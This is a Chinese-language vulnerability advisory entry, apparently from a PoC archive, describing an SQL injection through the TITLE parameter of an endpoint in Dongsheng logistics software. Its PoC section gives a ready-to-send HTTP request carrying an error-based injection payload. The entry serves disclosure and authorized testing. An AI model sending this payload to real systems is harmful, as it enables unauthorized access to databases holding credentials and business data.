---
title: 东胜物流软件 /PriceCarrier/OpSailingDateListHtmlGridSource.aspx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 东胜
product: 东胜物流软件
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/rrzokAv35KzZbmCDBpjjIx7g_KwLAKxKf3FfgaYQdZI-4ctSn5F9kGvp4hm_-5pcVlBg4NmoLZr_QtnbtOOnkeazxIwkIljUpdARz0tE8vHERSz6VyhOr7XvME3-kPcn_lwDsfRIY7Nrodbc6ToPDmo
references:
- https://mrxn.net/jswz/dongsheng-PriceCarrier-OpSailingDateListHtmlGridSource-sqli.html
- https://www.ddpoc.com/DVB-2026-11000.html
- https://cn-sec.com/archives/5054464.html
- https://cn-sec.com/archives/tag/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6
- https://starmap.dbappsecurity.com.cn/info/7130
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
- https://mrxn.net/jswz/dongsheng-PriceCarrier-OpSailingDateInfoGridSource-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetDataListCA%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 东胜物流软件 /PriceCarrier/OpSailingDateListHtmlGridSource.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rrzokAv35KzZbmCDBpjjIx7g_KwLAKxKf3FfgaYQdZI-4ctSn5F9kGvp4hm_-5pcVlBg4NmoLZr_QtnbtOOnkeazxIwkIljUpdARz0tE8vHERSz6VyhOr7XvME3-kPcn_lwDsfRIY7Nrodbc6ToPDmo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流软件
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理、仓库管理、运输管理等多种功能于一体的物流管理软件。该产品采用.NET技术栈开发，提供完整的物流业务流程管理，涵盖接单、调度、配载、运输、签收、结算等环节，广泛应用于第三方物流、货运代理、供应链管理等行业。东胜物流软件的 /PriceCarrier/OpSailingDateListHtmlGridSource.aspx 接口存在SQL注入漏洞，攻击者可以通过TITLE参数构造恶意的SQL语句，未经授权访问数据库，获取敏感信息（如管理员密码、用户数据）或对数据库进行破坏性操作。

## PoC

```http
GET /PriceCarrier/OpSailingDateListHtmlGridSource.aspx?handle=list&cur_page=1&show_page=10&TITLE=1'and+1<@@VERSION-- HTTP/1.1
```

独立文件：[`pocs/2026/2026_东胜物流软件-pricecarrier-opsailingdatelisthtmlgridsource-aspx-sql-注入漏洞.http`](../../pocs/2026/2026_东胜物流软件-pricecarrier-opsailingdatelisthtmlgridsource-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/dongsheng-PriceCarrier-OpSailingDateListHtmlGridSource-sqli.html
- https://www.ddpoc.com/DVB-2026-11000.html
- https://cn-sec.com/archives/5054464.html
- https://cn-sec.com/archives/tag/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6
- https://starmap.dbappsecurity.com.cn/info/7130
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
- https://mrxn.net/jswz/dongsheng-PriceCarrier-OpSailingDateInfoGridSource-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetDataListCA%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
